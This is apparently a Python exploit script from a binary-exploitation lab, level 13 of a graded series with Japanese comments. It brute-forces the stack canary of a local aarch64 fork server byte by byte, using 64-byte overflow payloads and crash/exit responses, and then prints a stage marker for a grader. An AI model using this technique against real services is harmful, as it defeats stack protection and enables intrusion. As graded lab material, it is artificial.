"""fork サーバの canary 総当たり（fork で値が変わらない）（Lv13）。"""

from .common import *

from . import marker as stage_marker
from .registry import LEVELS

# 1 回の送信で 1 回 fork する題材なので、送信回数がそのまま fork 数になる。上限を
# 置かないと、サーバ側が子を reap しないビルドに変わったときに pid を使い切り、
# 「canary を確定できなかった」という原因と無関係な失敗になる（x64 は MAX_FORKS=4000）。
MAX_FORKS = 4000


class ForkLimit(Exception):
    """fork の上限を超えた（サーバが子を reap していない疑い）。"""


def _recv_verdict(io) -> bytes | None:
    """fork サーバから 1 行の判定（`child signal` / `child exit`）を読む。EOF/タイムアウトは None。"""
    while True:                       # 子の "child ok" は判定に使えない
        try:
            line = io.recvline(timeout=15)
        except EOFError:
            return None
        if not line:
            return None
        if line.startswith((b"child signal", b"child exit")):
            return line.strip()


def main() -> bool:
    """fork サーバの canary 総当たり。

    子プロセスは fork で作られるので、canary は毎回同じ値。よって
    「間違えると落ちる／当たれば落ちない」だけで 1 バイトずつ確定できる。
    LSB は 0x00 と分かっているので 7 バイト、平均 128 回/バイト。

    サーバは「長さ 2 バイト + 本体」のバイナリ入力なので NUL も送れる。
    """
    io = spawn("hello_aarch64_fork", no_aslr=not LEVELS["Lv13"]["aslr"])
    forks = 0

    def send(payload: bytes) -> bytes | None:
        nonlocal forks
        forks += 1
        if forks > MAX_FORKS:
            raise ForkLimit(f"fork が {MAX_FORKS} 回を超えた（サーバが子を reap していない？）")
        io.send(len(payload).to_bytes(2, "little") + payload)
        return _recv_verdict(io)

    try:
        known = b"\x00"
        tries = []
        for _ in range(7):
            hit = None
            for guess in range(256):
                try:
                    ans = send(b"A" * 64 + known + bytes([guess]))
                except ForkLimit as e:
                    log.failure(str(e))
                    return False
                if ans is None:
                    log.failure("fork サーバが応答しない（時間切れ／切断）。判定を続けない")
                    return False
                if ans == b"child exit 0":
                    hit = guess
                    tries.append(guess + 1)
                    break
            if hit is None:
                log.failure("canary を確定できなかった")
                return False
            known += bytes([hit])

        log.success(f"canary={known.hex()} 試行={tries} 合計={sum(tries)}")
        ok = send(b"A" * 64 + known) == b"child exit 0"
        bad = send(b"A" * 64 + b"\x00" + b"\xff" * 7) == b"child signal 6"
        log.info(f"回収した値で通す={ok} / 誤った値で落ちる={bad}")
        return ok and bad
    finally:
        io.close()


def run() -> bool:
    ok = main()
    if ok:
        # verify.sh は台帳の marker が出力に出たかで判定する（文字列は台帳から引く）
        print(stage_marker(13))
    return ok
